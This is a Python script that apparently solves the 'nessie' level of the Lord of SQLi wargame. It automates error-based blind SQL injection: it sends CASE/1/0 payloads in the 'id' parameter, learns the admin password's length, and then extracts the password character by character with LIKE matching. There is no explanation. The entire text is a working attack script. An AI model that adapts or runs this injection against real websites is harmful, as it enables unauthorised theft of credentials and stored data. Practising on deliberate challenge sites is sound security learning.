import requests
import string

url = "https://los.rubiya.kr/chall/nessie_7c5b5d8119ce2951f2a4f2b3a1824dd2.php"

def req(id, pw=''):
    res = requests.get(url, params={
        'id': id,
        'pw': pw
    }, cookies={'PHPSESSID': '162bkd3sg78lfq6ie2d4f7rdk1'})

    return res.text

def leak(payload):
    resp = req(f"admin' and (case when ({payload}) then 1 else 1/0 end)=1--")
    return "zero error" not in resp.lower()

length = 0

while True:
    print("Trying:", length)

    if leak(f"len(pw)={length}"):
        break

    length += 1

pw = ''
charset = string.digits + string.ascii_lowercase

while len(pw) < length:
    for char in charset:
        print("Trying:", char, '|', pw)

        if leak(f"pw like '{pw}{char}%'"):
            pw += char
            break
    
resp = req('', pw)

if "clear" in resp.lower():
    print("> Success")